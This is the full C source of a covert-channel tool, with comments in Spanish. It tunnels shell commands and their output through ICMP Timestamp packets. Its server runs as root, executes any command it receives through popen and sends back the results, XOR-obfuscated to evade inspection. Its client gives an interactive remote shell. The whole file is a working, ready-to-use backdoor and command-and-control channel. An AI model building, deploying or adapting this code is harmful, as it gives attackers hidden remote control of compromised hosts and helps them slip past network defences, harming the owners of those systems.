/*
 * TimeStamp - ICMP Timestamp Covert Channel
 *
 * Transporta comandos dentro de paquetes ICMP Timestamp (tipo 13/14).
 * El servidor recibe comandos, los ejecuta y devuelve la salida.
 * El cliente envia comandos y muestra los resultados.
 *
 * Requiere privilegios de root (raw sockets).
 *
 * Uso:
 *   ./timestamp -s [-k clave]                  # Modo servidor
 *   ./timestamp -c <ip> [-k clave]             # Cliente interactivo
 *   ./timestamp -c <ip> -e "cmd" [-k clave]    # Comando unico
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <signal.h>
#include <errno.h>
#include <sys/socket.h>
#include <sys/time.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/ip_icmp.h>
#include <arpa/inet.h>
#include <time.h>

/* ── Configuracion ─────────────────────────────────────────────── */

#define MAGIC_ID        0x1337              /* Identificador ICMP    */
#define PAYLOAD_SIG     "\xDE\xAD\xC0\xDE" /* Firma de datos        */
#define SIG_LEN         4
#define MAX_CHUNK       1400               /* Datos max por paquete  */
#define RECV_BUF        65535
#define CMD_TIMEOUT     10                 /* Timeout respuesta (s)  */

/* ── Estructura ICMP Timestamp ─────────────────────────────────── */

struct icmp_ts {
    uint8_t  type;          /* 13 = request, 14 = reply              */
    uint8_t  code;          /* siempre 0                             */
    uint16_t cksum;
    uint16_t id;            /* identificador (MAGIC_ID)              */
    uint16_t seq;           /* numero de secuencia                   */
    uint32_t ts_orig;       /* originate timestamp                   */
    uint32_t ts_recv;       /* receive timestamp (total data len)    */
    uint32_t ts_xmit;       /* transmit timestamp                    */
    uint8_t  payload[];     /* [SIG 4 bytes][datos...]               */
} __attribute__((packed));

#define TS_HDRLEN  20   /* Tamano fijo cabecera ICMP Timestamp */

/* ── Variables globales ────────────────────────────────────────── */

static volatile int g_running = 1;
static char *g_key    = NULL;
static int   g_keylen = 0;

/* ── Utilidades ────────────────────────────────────────────────── */

static void sig_handler(int s)
{
    (void)s;
    g_running = 0;
}

static uint16_t icmp_checksum(const void *data, int len)
{
    const uint16_t *p = data;
    uint32_t sum = 0;

    for (; len > 1; len -= 2)
        sum += *p++;
    if (len == 1)
        sum += *(const uint8_t *)p;

    sum = (sum >> 16) + (sum & 0xFFFF);
    sum += (sum >> 16);
    return ~(uint16_t)sum;
}

static uint32_t ts_now_ms(void)
{
    struct timespec t;
    clock_gettime(CLOCK_REALTIME, &t);
    return (uint32_t)((t.tv_sec % 86400) * 1000 + t.tv_nsec / 1000000);
}

static void xor_buf(uint8_t *buf, int len)
{
    if (!g_key || g_keylen == 0) return;
    for (int i = 0; i < len; i++)
        buf[i] ^= (uint8_t)g_key[i % g_keylen];
}

static int create_raw_socket(void)
{
    int fd = socket(AF_INET, SOCK_RAW, IPPROTO_ICMP);
    if (fd < 0) {
        perror("[!] socket() - necesitas root");
        exit(EXIT_FAILURE);
    }
    return fd;
}

/* ── Enviar paquete ICMP Timestamp ─────────────────────────────── */

static int send_ts(int fd, const struct sockaddr_in *dst,
                   uint8_t type, uint16_t seq,
                   uint32_t total_len,
                   const void *data, int dlen)
{
    uint8_t buf[TS_HDRLEN + SIG_LEN + MAX_CHUNK];
    struct icmp_ts *pkt = (struct icmp_ts *)buf;
    int pktlen = TS_HDRLEN + SIG_LEN + dlen;

    memset(buf, 0, sizeof(buf));
    pkt->type    = type;
    pkt->code    = 0;
    pkt->id      = htons(MAGIC_ID);
    pkt->seq     = htons(seq);
    pkt->ts_orig = htonl(ts_now_ms());
    pkt->ts_recv = htonl(total_len);    /* longitud total de datos */
    pkt->ts_xmit = htonl(ts_now_ms());

    /* Firma + datos */
    memcpy(pkt->payload, PAYLOAD_SIG, SIG_LEN);
    if (data && dlen > 0)
        memcpy(pkt->payload + SIG_LEN, data, dlen);

    /* Ofuscar payload (firma + datos) */
    xor_buf(pkt->payload, SIG_LEN + dlen);

    pkt->cksum = icmp_checksum(pkt, pktlen);

    return sendto(fd, pkt, pktlen, 0,
                  (const struct sockaddr *)dst, sizeof(*dst));
}

/* ── Verificar y decodificar payload recibido ──────────────────── */

static const uint8_t *verify_payload(uint8_t *payload, int payload_len,
                                     int *out_len)
{
    if (payload_len < SIG_LEN)
        return NULL;

    /* Verificar firma (copia temporal para no corromper si falla) */
    uint8_t sig_check[SIG_LEN];
    memcpy(sig_check, payload, SIG_LEN);
    xor_buf(sig_check, SIG_LEN);

    if (memcmp(sig_check, PAYLOAD_SIG, SIG_LEN) != 0)
        return NULL;

    /* Decodificar payload completo in-place */
    xor_buf(payload, payload_len);

    *out_len = payload_len - SIG_LEN;
    return payload + SIG_LEN;
}

/* ── Modo Servidor ─────────────────────────────────────────────── */

static void run_server(int fd)
{
    uint8_t buf[RECV_BUF];

    printf(
        "\n"
        "  ╔══════════════════════════════════════╗\n"
        "  ║     TimeStamp Server  [ICMP TS]      ║\n"
        "  ╚══════════════════════════════════════╝\n\n"
    );
    printf("[*] Escuchando paquetes ICMP Timestamp...\n");
    printf("[*] Magic ID : 0x%04X\n", MAGIC_ID);
    if (g_key) printf("[*] Clave XOR: %s\n", g_key);
    printf("[*] Ctrl+C para detener\n\n");

    while (g_running) {
        struct sockaddr_in src;
        socklen_t slen = sizeof(src);

        int n = recvfrom(fd, buf, sizeof(buf), 0,
                         (struct sockaddr *)&src, &slen);
        if (n < 0) {
            if (errno == EINTR) continue;
            continue;
        }

        /* Parsear cabecera IP */
        struct iphdr *ip = (struct iphdr *)buf;
        int ihl = ip->ihl * 4;
        int icmplen = n - ihl;

        if (icmplen < TS_HDRLEN)
            continue;

        struct icmp_ts *pkt = (struct icmp_ts *)(buf + ihl);

        /* Solo nuestros Timestamp Request (tipo 13) */
        if (pkt->type != 13 || pkt->code != 0)
            continue;
        if (ntohs(pkt->id) != MAGIC_ID)
            continue;

        int payload_len = icmplen - TS_HDRLEN;
        int data_len;
        const uint8_t *data = verify_payload(pkt->payload, payload_len,
                                             &data_len);
        if (!data || data_len <= 0)
            continue;

        /* Extraer comando */
        char cmd[MAX_CHUNK + 1];
        int clen = (data_len > MAX_CHUNK) ? MAX_CHUNK : data_len;
        memcpy(cmd, data, clen);
        cmd[clen] = '\0';

        struct in_addr saddr = { .s_addr = ip->saddr };
        printf("[>] %s : %s\n", inet_ntoa(saddr), cmd);

        /* Ejecutar comando */
        char output[RECV_BUF];
        int olen = 0;

        FILE *fp = popen(cmd, "r");
        if (fp) {
            while (olen < (int)sizeof(output) - 1) {
                int r = fread(output + olen, 1,
                              sizeof(output) - 1 - olen, fp);
                if (r <= 0) break;
                olen += r;
            }
            pclose(fp);
        } else {
            olen = snprintf(output, sizeof(output),
                            "popen error: %s\n", strerror(errno));
        }

        /* Enviar respuesta en chunks como Timestamp Reply (tipo 14) */
        struct sockaddr_in dst;
        memset(&dst, 0, sizeof(dst));
        dst.sin_family      = AF_INET;
        dst.sin_addr.s_addr = ip->saddr;

        int offset  = 0;
        uint16_t sq = 0;

        if (olen == 0) {
            send_ts(fd, &dst, 14, 0, 0, NULL, 0);
            sq = 1;
        } else {
            while (offset < olen) {
                int chunk = olen - offset;
                if (chunk > MAX_CHUNK) chunk = MAX_CHUNK;

                send_ts(fd, &dst, 14, sq++, (uint32_t)olen,
                        output + offset, chunk);
                offset += chunk;

                if (offset < olen) usleep(5000);
            }
        }

        printf("[<] %d bytes en %d paquete(s)\n\n", olen, (int)sq);
    }

    printf("\n[*] Servidor detenido.\n");
}

/* ── Cliente: enviar comando y recibir respuesta ───────────────── */

static void client_exec(int fd, const char *ip, const char *cmd)
{
    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;

    if (inet_pton(AF_INET, ip, &dst.sin_addr) != 1) {
        fprintf(stderr, "[!] IP invalida: %s\n", ip);
        return;
    }

    int clen = strlen(cmd);
    if (clen > MAX_CHUNK) {
        fprintf(stderr, "[!] Comando muy largo (max %d bytes)\n", MAX_CHUNK);
        return;
    }

    /* Enviar comando como ICMP Timestamp Request (tipo 13) */
    send_ts(fd, &dst, 13, 1, (uint32_t)clen, cmd, clen);

    /* Recibir respuesta */
    struct timeval tv = { .tv_sec = CMD_TIMEOUT, .tv_usec = 0 };
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));

    char output[RECV_BUF];
    int out_total  = 0;
    uint32_t expected = 0;
    int started    = 0;
    uint8_t buf[RECV_BUF];

    while (1) {
        struct sockaddr_in src;
        socklen_t slen = sizeof(src);

        int n = recvfrom(fd, buf, sizeof(buf), 0,
                         (struct sockaddr *)&src, &slen);
        if (n < 0) {
            if (errno == EAGAIN || errno == EWOULDBLOCK) {
                if (!started)
                    fprintf(stderr, "[!] Timeout - sin respuesta\n");
                break;
            }
            if (errno == EINTR) break;
            continue;
        }

        struct iphdr *iph = (struct iphdr *)buf;
        int ihl     = iph->ihl * 4;
        int icmplen = n - ihl;

        if (icmplen < TS_HDRLEN)
            continue;

        struct icmp_ts *pkt = (struct icmp_ts *)(buf + ihl);

        /* Solo nuestros Timestamp Reply (tipo 14) */
        if (pkt->type != 14)
            continue;
        if (ntohs(pkt->id) != MAGIC_ID)
            continue;

        int payload_len = icmplen - TS_HDRLEN;
        int data_len;
        const uint8_t *data = verify_payload(pkt->payload, payload_len,
                                             &data_len);
        if (!data)
            continue;   /* auto-reply del kernel u otro paquete */

        if (!started) {
            expected = ntohl(pkt->ts_recv);
            started  = 1;
        }

        if (data_len > 0 &&
            out_total + data_len <= (int)sizeof(output) - 1) {
            memcpy(output + out_total, data, data_len);
            out_total += data_len;
        }

        if (expected == 0 || (uint32_t)out_total >= expected)
            break;
    }

    output[out_total] = '\0';
    printf("%s", output);
}

/* ── Cliente interactivo (shell) ───────────────────────────────── */

static void client_shell(int fd, const char *ip)
{
    char line[MAX_CHUNK + 1];

    printf(
        "\n"
        "  ╔══════════════════════════════════════╗\n"
        "  ║     TimeStamp Client  [ICMP TS]      ║\n"
        "  ╚══════════════════════════════════════╝\n\n"
    );
    printf("[*] Shell ICMP Timestamp -> %s\n", ip);
    if (g_key) printf("[*] Clave XOR: %s\n", g_key);
    printf("[*] Escribe 'exit' para salir\n\n");

    while (g_running) {
        printf("ts> ");
        fflush(stdout);

        if (!fgets(line, sizeof(line), stdin))
            break;

        line[strcspn(line, "\n")] = '\0';

        if (!*line)
            continue;
        if (strcmp(line, "exit") == 0 || strcmp(line, "quit") == 0)
            break;

        client_exec(fd, ip, line);
    }

    printf("\n[*] Sesion terminada.\n");
}

/* ── Uso ───────────────────────────────────────────────────────── */

static void usage(const char *prog)
{
    fprintf(stderr,
        "\n"
        "  TimeStamp - ICMP Timestamp Covert Channel\n\n"
        "  Uso:\n"
        "    %s -s [-k clave]                  Modo servidor\n"
        "    %s -c <ip> [-k clave]             Cliente interactivo\n"
        "    %s -c <ip> -e <cmd> [-k clave]    Comando unico\n\n"
        "  Opciones:\n"
        "    -s          Modo servidor (escuchar y ejecutar)\n"
        "    -c <ip>     Modo cliente (IP del servidor)\n"
        "    -e <cmd>    Ejecutar un solo comando\n"
        "    -k <clave>  Clave de ofuscacion XOR\n"
        "    -h          Mostrar esta ayuda\n\n"
        "  Requiere root (raw sockets).\n\n",
        prog, prog, prog);
}

/* ── Main ──────────────────────────────────────────────────────── */

int main(int argc, char *argv[])
{
    int   server = 0;
    char *target = NULL;
    char *single = NULL;
    int   opt;

    while ((opt = getopt(argc, argv, "sc:e:k:h")) != -1) {
        switch (opt) {
        case 's': server = 1;                                    break;
        case 'c': target = optarg;                               break;
        case 'e': single = optarg;                               break;
        case 'k': g_key = optarg; g_keylen = (int)strlen(optarg); break;
        case 'h': usage(argv[0]); return 0;
        default:  usage(argv[0]); return 1;
        }
    }

    if (!server && !target) {
        usage(argv[0]);
        return 1;
    }
    if (server && target) {
        fprintf(stderr, "[!] -s y -c son mutuamente excluyentes\n");
        return 1;
    }

    signal(SIGINT,  sig_handler);
    signal(SIGPIPE, SIG_IGN);

    int fd = create_raw_socket();

    if (server)
        run_server(fd);
    else if (single)
        client_exec(fd, target, single);
    else
        client_shell(fd, target);

    close(fd);
    return 0;
}
